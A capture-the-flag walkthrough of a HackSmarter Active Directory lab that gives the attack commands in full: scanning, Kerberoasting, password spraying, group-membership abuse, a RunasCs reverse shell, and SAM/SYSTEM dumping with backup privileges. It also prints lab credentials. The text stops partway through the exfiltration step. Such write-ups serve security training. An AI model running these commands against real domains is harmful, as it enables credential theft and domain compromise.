---
title: Messenger Walkthrough - Hacksmarter
description: "Messenger Hacksmarter walkthrough: Bloodhound, password spraying, SAM/SYSTEM dumping, ligolo pivoting and DCSync to reach admin on the domain controller."
date: 2026-12-08 00:00:00 +0000
categories: [HackSmarter]
tags: [Active Directory, Windows, Privilege Escalation, DLL hijacking, Bloodhound]
media_subpath: /assets/img/messenger-walkthrough/
render_with_liquid: false
---

![Overview - Messenger walkthrough, screenshot 1](image.png){: width="417" height="427" }

---
## Scope

| IP          | Domain               |
| ----------- | -------------------- |
| 10.0.27.145 | MSGSRV01.sern.local  |
| 10.0.25.70  | FILESRV01.sern.local |
| 10.0.22.101 | DC01.sern.local      |

---
### Credentials

| Username | kyoma          |
| ------------ | -------------- |
| Password | FutureGadget17 |

---
## Machine Specific Summary Checklist
* [ ] We are provided with the credentials.
* [ ] Initiate Nmap scan on all Ips.
* [ ] We are connected to every machines, so we can generate hosts file simultaneously.
* [ ] List all users who are available in the DC
* [ ] Generate Hosts file of all IPs and store it into `/etc/hosts`
* [ ] Exfilterate AD data using bloodhound-python
* [ ] Analyse bloodhound users permission and other privileges.
* [ ] Using Kerbrute.
* [ ] ASRep Roasting and Cracking Hash
* [ ] Kerberoasting and Cracking Hash
* [ ] Analyse Bloodhound and Adding user (svc_backup) to File Management Groups
* [ ] Checking `svc_backup` privileges on all IPs
* [ ] Go for FILESRV01 and take access or enumerate smb shares to find something meaningful.
	* [ ] Smbclient access over FILESRV01
	* [ ] DEV & HR Share Enumeration
	* [ ] NTLM Relay Attack
	* [ ] NTLM Theft Attack
	* [ ] Share Enumeration
	* [ ] Password spraying
	* [ ] Use `runasc` to login as `svc_backup`
	* [ ] Exfiltrating SAM and SYSTEM file via 2 methods
	* [ ] Impacket-Secretdump to get Administrator hashes.
* [ ] Go to MSGSRV01
	* [ ] Shell as Moeka
* [ ] Privilege Escalation
	* [ ] Output Messenger Server
	* [ ] Enumerate Output Messenger Server port numbers, services etc
	* [ ] Port forwarding via `ligolo`
	* [ ] analyze `braun` user privilege on Bloodhound
	* [ ] `DCSync` attack via brain user tool used `impacket-dacledit`
	* [ ] Shell as Admin on DC

---
## Pre-Hacking Documentation

### Prepare Directories

```
for i in 10.0.22.101 10.0.25.70 10.0.27.145;do mkdir $i; done;
```

![Prepare Directories - Messenger walkthrough, screenshot 2](image-1.png){: width="685" height="144" }
### Start Bloodhound

![Start Bloodhound - Messenger walkthrough, screenshot 3](image-2.png){: width="956" height="428" }

---
# Starting of Walkthrough
## Enumeration
---
We will start by initiating Nmap scan on the connected network - this confirms there is no Pivoting in this machine scenario.
### 10.0.22.101 Nmap scan. (DC01)

```
# Nmap 7.99 scan initiated Wed Nov 25 10:27:48 2026 as: /usr/lib/nmap/nmap -vvv -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49667,49669,49672,49685,61277,61288 -sV -v -A -Pn -oN nmap.txt 10.0.22.101
Nmap scan report for 10.0.22.101
Host is up, received user-set (0.20s latency).
Scanned at 2026-11-25 10:27:50 UTC for 122s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-11-25 10:27:56Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: sern.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: sern.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-11-25T10:29:41+00:00; -2s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: SERN
|   NetBIOS_Domain_Name: SERN
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: sern.local
|   DNS_Computer_Name: DC01.sern.local
|   DNS_Tree_Name: sern.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-25T10:29:01+00:00
| ssl-cert: Subject: commonName=DC01.sern.local
| Issuer: commonName=DC01.sern.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-12T15:53:54
| Not valid after:  2027-04-13T15:53:54
| MD5:     49cf 0848 9164 092a 7a23 945e 8b1c d130
| SHA-1:   7cca 3bb9 cf7a ed26 410c 74c9 d181 97b8 409f 03e7
| SHA-256: c233 fce1 232d be2e 9ead 971c 17dc 998a 85ff 43f7 aaa7 12ae bcb3 f24d aafc bca0
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQIi0xULH6zK9DijdLkuF8TTANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9EQzAxLnNlcm4ubG9jYWwwHhcNMjYxMDEyMTU1MzU0WhcNMjcw
| NDEzMTU1MzU0WjAaMRgwFgYDVQQDEw9EQzAxLnNlcm4ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQC20hunIgxwOJaC6lItUVbsCPz1LkvY+kKD
| 2OOW102rpBSqUtgCP4eoApThY0vShGd4Yp9rIfvZ15w0YLjbW70grmxDCbvlqPCe
| IXSgKufZMdDXDU33kqwTOF1ZVTr/F9wX++NNywrFHip2lw2ekVgyWaGPTEOEk4xZ
| H4yU2HsOJoPOnVfmmLXiDwilIKuhiX/a3z5ihtrDo0gYfsrAE2/TY/G+21oat+m6
| 7iQK4mbbeTa68tqRKdN/5R6cDgSPtAzpG1Ofdgi/A3rukcUdoV/xubv63T1k246v
| 0UlGz6RinTCGfi0FxzqSsdbcsMbpPfwwDhIM1+NaU0lf83lJa6LNAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAE9oEZzfGaA6G6U12mCCdP95OdJcCzCA9paj44C8wrabt2cM5FixuCWoZ
| 38BzTtcN3iazliR/aDZqnQEOjgEYhlUR1GbX/Tfs0f3rj0tHUpdglVABCM0sQC4I
| 2gVrHxTaHsrtWqRdtM+LDDku1oTIZ3O4mwU4ffzoUnPekQwMOPu1+w1A08jScI6e
| O7jTRSjhlevC/+UG6NuGZhl0znhh1zilmeAOU0Hw3Prn+0uE1r+yITmeYB5coFHw
| muorDm8dpHEjjtmpBgaDG+n+1rWR7PYpR2Gcf2JxrOgGQc/z2yEhPTN+J9IOb0yB
| Vnhl6RVv3jt4s7UEP7mkIUbKuOCoBw==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49672/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49685/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
61277/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
61288/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=11/25%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B06B8A0%P=x86_64-pc-linux-gnu)
SEQ(SP=108%GCD=1%ISR=10C%TI=I%TS=A)
SEQ(SP=FE%GCD=1%ISR=108%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.017 days (since Wed Nov 25 10:05:58 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=254 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-11-25T10:29:01
|_  start_date: N/A
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 17739/tcp): CLEAN (Timeout)
|   Check 2 (port 39029/tcp): CLEAN (Timeout)
|   Check 3 (port 52644/udp): CLEAN (Timeout)
|   Check 4 (port 57222/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 135/tcp)
HOP RTT       ADDRESS
1   198.70 ms 10.200.0.1
2   ...
3   201.63 ms 10.0.22.101

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Nov 25 10:29:52 2026 -- 1 IP address (1 host up) scanned in 124.13 seconds
```
### 10.0.25.70 Nmap Scan. (FILESRV01)

```
# Nmap 7.99 scan initiated Wed Nov 25 10:28:11 2026 as: /usr/lib/nmap/nmap -vvv -p 135,445,3389,5985,49668 -sV -v -A -Pn -oN nmap.txt 10.0.25.70
Nmap scan report for 10.0.25.70
Host is up, received user-set (0.21s latency).
Scanned at 2026-11-25 10:28:12 UTC for 116s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-11-25T10:30:06+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=FILESRV01.sern.local
| Issuer: commonName=FILESRV01.sern.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-12T16:45:11
| Not valid after:  2027-04-13T16:45:11
| MD5:     eae5 12f9 955d 1e07 8406 e09f e298 045a
| SHA-1:   ac8e 6a72 3d62 7449 baae b2cb c96f f1d3 a8d6 7274
| SHA-256: 67f9 844f 21e2 7141 ee4a 0b10 cd09 cd7c 9a01 6e9d 1f33 9b57 4dfb 4a20 7969 3ba7
| -----BEGIN CERTIFICATE-----
| MIIC7DCCAdSgAwIBAgIQU/GvpNfvsI1ORo6L1kRAUDANBgkqhkiG9w0BAQsFADAf
| MR0wGwYDVQQDExRGSUxFU1JWMDEuc2Vybi5sb2NhbDAeFw0yNjEwMTIxNjQ1MTFa
| Fw0yNzA0MTMxNjQ1MTFaMB8xHTAbBgNVBAMTFEZJTEVTUlYwMS5zZXJuLmxvY2Fs
| MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA4FgOQxYAPYnotZaclumq
| SIYNzbiUooG3qwYBOom8AdwgmL2inJBxqjr0So8XBNoRkQ2DRUXCLR5kWd5eV8+m
| M5nEH7A8ibHzxku1utyenHE5e2Z2CP38a4wX97UdOV9Hb6EBG5JF7BzmxUWM5zFN
| plEQvC4M48A4RJDWs77RvlgZkY4R5CkJCZOdp69vHZr7WPcA21h03ecGYeFYx4D9
| TFkcutY3CQ81LyM2Lwx7l7z+dqbYpSGcpJowjAvZMqTsX0rSSymrJP4YAyymSRaA
| M7Etjfmyv/rJrKv81vFO1kjrzLqEQ7cZ7NqqtT1GPffTh3ScxfKoL0pFXI/cLE14
| wQIDAQABoyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJ
| KoZIhvcNAQELBQADggEBALpMeVWG1+E8hS1rRdLQcFQDRosJ3WBJvEpjNUbOAa4+
| UgZ31d9vGkvcsFe5WI+rtH6fACLVf//rAbViIr9rN6jDy5GyIjaowSsd0cm042Y0
| lLZKIi78/HU62cKlOeZG2Lz1O3WNYpNaxJ0hTrcLPQZ9haFcHgrIs5qH/3KvXfzN
| BQmjKmTEA2BYH/6+SGbSbrETTdhPgwb2KQSghindK5XZd+sJJHyUwwzWz495PtFc
| M1tZERDVIQkWVDZyzWKbkZh9g4ICkiUYRYw+bN3Q/r8gr4j+DvzXJMNXyJI/phBo
| GtDUxNPsZOZhPd+JNQ3ygzuHEup36ZlEmLM5MB4iTHU=
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: SERN
|   NetBIOS_Domain_Name: SERN
|   NetBIOS_Computer_Name: FILESRV01
|   DNS_Domain_Name: sern.local
|   DNS_Computer_Name: FILESRV01.sern.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-25T10:29:27+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=11/25%OT=135%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B06B8B0%P=x86_64-pc-linux-gnu)
SEQ(SP=103%GCD=1%ISR=107%TI=I%TS=A)
SEQ(SP=FC%GCD=1%ISR=10B%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.017 days (since Wed Nov 25 10:05:52 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=259 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 0s, deviation: 2s, median: 0s
| smb2-time: 
|   date: 2026-11-25T10:29:30
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 44275/tcp): CLEAN (Timeout)
|   Check 2 (port 36457/tcp): CLEAN (Timeout)
|   Check 3 (port 55199/udp): CLEAN (Timeout)
|   Check 4 (port 32561/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

TRACEROUTE (using port 3389/tcp)
HOP RTT       ADDRESS
1   195.45 ms 10.200.0.1
2   ...
3   195.74 ms 10.0.25.70

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Nov 25 10:30:08 2026 -- 1 IP address (1 host up) scanned in 117.47 seconds
```

### 10.0.27.145 Nmap Scan. (MSGSRV01)

```
cat nmap.txt 
# Nmap 7.99 scan initiated Wed Nov 25 10:31:23 2026 as: /usr/lib/nmap/nmap -vvv -p 139,445,3389,5985 -sV -v -A -Pn -oN nmap.txt 10.0.27.145
Nmap scan report for 10.0.27.145
Host is up, received user-set (0.22s latency).
Scanned at 2026-11-25 10:31:24 UTC for 70s

PORT     STATE SERVICE       REASON          VERSION
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds? syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: SERN
|   NetBIOS_Domain_Name: SERN
|   NetBIOS_Computer_Name: MSGSRV01
|   DNS_Domain_Name: sern.local
|   DNS_Computer_Name: MSGSRV01.sern.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-25T10:31:53+00:00
| ssl-cert: Subject: commonName=MSGSRV01.sern.local
| Issuer: commonName=MSGSRV01.sern.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-12T18:57:57
| Not valid after:  2027-04-13T18:57:57
| MD5:     87cb b80b 126d 3a65 fc95 4fdd 9f46 d815
| SHA-1:   98b7 a94a 8e69 d794 dbbe 6d27 9795 058e 8289 6cb2
| SHA-256: 9f7f ce26 9c26 e33f 745d 4ead 8c04 d76b ecbe e3b0 9c1c ac55 69ed 7f28 0f4b a7be
| -----BEGIN CERTIFICATE-----
| MIIC6jCCAdKgAwIBAgIQXEHe2mNNFoBDTzJ3F9uv9TANBgkqhkiG9w0BAQsFADAe
| MRwwGgYDVQQDExNNU0dTUlYwMS5zZXJuLmxvY2FsMB4XDTI2MTAxMjE4NTc1N1oX
| DTI3MDQxMzE4NTc1N1owHjEcMBoGA1UEAxMTTVNHU1JWMDEuc2Vybi5sb2NhbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAPcujZa4/wcBwR7Q6g8sKgeq
| A6qPHwgwn7qCDOQyGDyjSXZpfeUaH3q90Lu7U5BPMltdik0+lKg2lKbyzGVyRDcy
| FrBsOKGA9pzLFCR33Zsjet2kmuUIJYy3dt8DzfULO7XK3otAtLuFtDiDiLAovGk/
| 2ZtjlDoanB6zKGdAV2da3sfq6+1OsdJFuxoqtBQU6XfqhXYlVEWSKQFRDROMNenG
| ZsZC+7im8o4IU0UTzyrjnkGRCoUK42JQs3hIkuB82kgsGdMfTAMGesmQM25HcDUr
| Ny8ZrN/KdWi2xcXpBBgj7Xj4klNDgRcFckNlHykfEh0A9Wzm3fg3iRcqjVMNqREC
| AwEAAaMkMCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqG
| SIb3DQEBCwUAA4IBAQAybrAkSsestkBr38vz1EphF6X1BWTZ71HnBO/Y3cksCc/S
| 6DwPDgHjVZTaNOz6lu5NoCQJlmK8AOq/YblY2a2lF2mI5LNdQyLiR8YqErlwPK4g
| BLLFUTf/WBJXPsmkQ+uWuTT+bPfR36AyX+dPVqHQQsXV9+JkZdnUmKkfOluNmZdr
| 0QhyWs8vgBPvbWjUXiBzFeIBX4HKkkl52K28Dr7AN2fu3Y1yRSOGDtb/ELR5efoO
| jqgDWDDQfk6mi0I957jYlJBgLslUJfSyCAS/F25ZgWMG1LNpmiapShHu03/B3KuB
| d+0YuvDPSequRIl5R/k+0M/kYA/FLJmGnLYXOtcb
|_-----END CERTIFICATE-----
|_ssl-date: 2026-11-25T10:32:35+00:00; +1s from scanner time.
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2016|2012 (87%)
OS CPE: cpe:/o:microsoft:windows_server_2016 cpe:/o:microsoft:windows_server_2012:r2
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2016 (87%), Microsoft Windows Server 2012 R2 (85%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=11/25%OT=139%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B06B942%P=x86_64-pc-linux-gnu)
SEQ(SP=105%GCD=2%ISR=109%TI=I%TS=A)
SEQ(SP=106%GCD=1%ISR=10E%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=2000%W2=2000%W3=2000%W4=2000%W5=2000%W6=2000)
ECN(R=Y%DF=Y%TG=80%W=2000%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.018 days (since Wed Nov 25 10:05:58 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 26359/tcp): CLEAN (Timeout)
|   Check 2 (port 42008/tcp): CLEAN (Timeout)
|   Check 3 (port 32525/udp): CLEAN (Timeout)
|   Check 4 (port 21466/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 0s, deviation: 1s, median: -1s
| smb2-time: 
|   date: 2026-11-25T10:31:55
|_  start_date: N/A

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   217.33 ms 10.200.0.1
2   ...
3   219.50 ms 10.0.27.145

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Nov 25 10:32:34 2026 -- 1 IP address (1 host up) scanned in 71.13 seconds
```

## List all users in DC.

```
for i in 10.0.22.101 10.0.25.70 10.0.27.145;do nxc smb $i -u 'kyoma' -p 'FutureGadget17';done;
```

![List all users in DC - Messenger walkthrough, screenshot 4](image-3.png){: width="943" height="229" }

```
nxc smb 10.0.22.101 -u 'kyoma' -p 'FutureGadget17' --users-export user.txt
```

![List all users in DC - Messenger walkthrough, screenshot 5](image-4.png){: width="949" height="483" }
## Generate Hosts File

```
for i in 10.0.22.101 10.0.25.70 10.0.27.145;do nxc smb $i -u 'kyoma' -p 'FutureGadget17' --generate-hosts-file $i/hosts.txt;done;
```

![Generate Hosts File - Messenger walkthrough, screenshot 6](image-5.png){: width="938" height="248" }

```
cat 10.0.22.101/hosts.txt && cat 10.0.25.70/hosts.txt && cat 10.0.27.145/hosts.txt 
cat /etc/hosts
```

![Generate Hosts File - Messenger walkthrough, screenshot 7](image-6.png){: width="929" height="490" }
## Active Directory Data Exfiltration via Bloodhound-Python

```
bloodhound-python -u 'kyoma' -p 'FutureGadget17' -d 'sern.local' -ns 10.0.22.101 -c ALL --zip --dns-tcp
```

![Active Directory Data Exfiltration via Bloodhound-Python - Messenger walkthrough, screenshot 8](image-7.png){: width="940" height="450" }
## Bloodhound Analysis

No luck here

![Bloodhound Analysis - Messenger walkthrough, screenshot 9](image-8.png){: width="1587" height="833" }

## Using Kerbrute

```
kerbrute userenum -d sern.local --dc DC01.sern.local user.txt
```

![Using Kerbrute - Messenger walkthrough, screenshot 10](image-9.png){: width="807" height="411" }
## ASRep Roasting (Didn't work)

```
impacket-GetNPUsers sern.local/ -dc-ip 10.0.22.101 -usersfile user.txt -outputfile asrep_hash.txt
```

![ASRep Roasting (Didn't work) - Messenger walkthrough, screenshot 11](image-10.png){: width="930" height="247" }
## Kerberoasting

```
impacket-GetUserSPNs -request -dc-ip 10.0.22.101 sern.local/kyoma:[REDACTED]
```

![Kerberoasting - Messenger walkthrough, screenshot 12](image-11.png){: width="958" height="695" }

```
echo '[REDACTED]' > hash.txt

john hash.txt -w=/usr/share/wordlists/rockyou.txt 
```

![Kerberoasting - Messenger walkthrough, screenshot 13](image-12.png){: width="949" height="641" }
## Analysing Bloodhound

![Analysing Bloodhound - Messenger walkthrough, screenshot 14](image-13.png){: width="1614" height="730" }

Ok at first i thought what is File Management, but after some enumeration I found out it is nothing but smb server access.

So `svc_backup` has GenericWrite access over File Management groups, meaning `svc_backup` can add any user in the File Management groups, but the group itself has no members.

![Analysing Bloodhound - Messenger walkthrough, screenshot 15](image-14.png){: width="845" height="508" }

Let's add `svc_backup` in the group.

```
net rpc group addmem "File Management" "svc_backup" -U "sern.local"/"svc_backup"%[REDACTED] -S DC01.sern.local
```

![Analysing Bloodhound - Messenger walkthrough, screenshot 16](image-15.png){: width="953" height="141" }
## Checking `svc_backup` privileges on all IPs.

DC01

![Checking svc_backup privileges on all IPs - Messenger walkthrough, screenshot 17](image-16.png){: width="945" height="276" }

FILESRV01 (We know where we want to go now).

![Checking svc_backup privileges on all IPs - Messenger walkthrough, screenshot 18](image-17.png){: width="962" height="280" }

MSGSRV01

![Checking svc_backup privileges on all IPs - Messenger walkthrough, screenshot 19](image-18.png){: width="939" height="222" }

## Go for FILESRV01 and take access or enumerate smb shares to find something meaningful.

```
for i in smb winrm;do nxc $i 10.0.25.70 -u user.txt -p pass.txt --continue-on-success; done;
```

Found Nothing

![Go for FILESRV01 and take access or enumerate smb shares to find - Messenger walkthrough, screenshot 20](image-19.png){: width="946" height="892" }
### Smbclient access over FILESRV01

Since we have READ,WRITE access over C$ i already tried SAM and SYSTEM dumping but it doesn't work for me.

![Smbclient access over FILESRV01 - Messenger walkthrough, screenshot 21](image-20.png){: width="711" height="432" }

We were given with 2 full rights share let's enumerate all the content.
### NTLM Relay attack

![NTLM Relay attack - Messenger walkthrough, screenshot 22](image-21.png){: width="960" height="339" }

![NTLM Relay attack - Messenger walkthrough, screenshot 23](image-22.png){: width="960" height="799" }

### NTLM Theft

![NTLM Theft - Messenger walkthrough, screenshot 24](image-23.png){: width="931" height="553" }

![NTLM Theft - Messenger walkthrough, screenshot 25](image-24.png){: width="736" height="122" }

![NTLM Theft - Messenger walkthrough, screenshot 26](image-25.png){: width="954" height="878" }

### Share Enuemration

DEV share

![Share Enuemration - Messenger walkthrough, screenshot 27](image-26.png){: width="952" height="406" }

HR share

![Share Enuemration - Messenger walkthrough, screenshot 28](image-27.png){: width="954" height="405" }
#### Enumeration 

Found one password.

![Enumeration - Messenger walkthrough, screenshot 29](image-28.png){: width="796" height="385" }

## Password Spraying

```
for i in smb winrm ldap; do nxc $i 10.0.25.70 -u user.txt -p [Redacted]; done;
```
![Password Spraying - Messenger walkthrough, screenshot 30](image-29.png){: width="953" height="247" }

And yes now we have proper windows shell access because of nae user.

![Password Spraying - Messenger walkthrough, screenshot 31](image-30.png){: width="952" height="418" }

Alternatively i have added `user:pass` the scan over all IPs. Now let's take evil-winrm access

![Password Spraying - Messenger walkthrough, screenshot 32](image-31.png){: width="950" height="300" }

![Password Spraying - Messenger walkthrough, screenshot 33](image-32.png){: width="887" height="382" }

## Use `runasc` to login as `svc_backup`

Now, we have a problem here because svc_backup user doesn't have any shell access, but instead we are provided with nae user with no acccess.

We now have two options 
* Perform NTLM relay attack and grab privileged user shell (which we did 2 times but ended up with nothing).
* use `runas` command to login as `svc_backup` user. (Let's go with this).

Let's upload the runacs.exe, 

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 34](image-33.png){: width="772" height="168" }

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 35](image-34.png){: width="944" height="171" }

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 36](image-35.png){: width="945" height="184" }

Nothing serious here i just wanted to check whether some credentials are saved here or not.

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 37](image-36.png){: width="408" height="130" }

```
./RunasCs.exe svc_backup ibm.2000 -d sern.local "C:\temp\shell.exe"
```

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 38](image-37.png){: width="960" height="90" }

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 39](image-38.png){: width="942" height="307" }

OMG again

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 40](image-39.png){: width="716" height="218" }

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 41](image-40.png){: width="967" height="523" }

Here i will tell you something since we don't have any privileges, but i can't understand then why nxc shows READ,WRITE access over svc_backup account, something is not adding up because this user has READ,WRITE over C$ (default share) meaning svc_backup has all neccessary privileges there.

So again we use runasc but with some tweeks like whether uac is not letting us access the user full potential.

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 42](image-41.png){: width="943" height="157" }

We get the reverse shell.

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 43](image-42.png){: width="956" height="287" }

Ok now we can see the `svc_backup` has `SeBackupPrivileges` and `SeRestorePrivileges`. We might think that importing SAM and SYSTEM is impossible, but here's a catch because the privileges are disabled it doesn't mean we cannot use it.

![Use runasc to login as svc_backup - Messenger walkthrough, screenshot 44](image-43.png){: width="873" height="279" }

I will use `/temp` directory to store SAM and SYSTEM. Now we get 2 options to download the file.
* Via evil-winrm (Slow)
* via smbclient (fast)

We will try both
## Exfiltrating SAM and SYSTEM file via 2 methods

1. Via Evil-Winrm

![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 45](image-44.png){: width="520" height="177" }

![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 46](image-45.png){: width="725" height="218" }

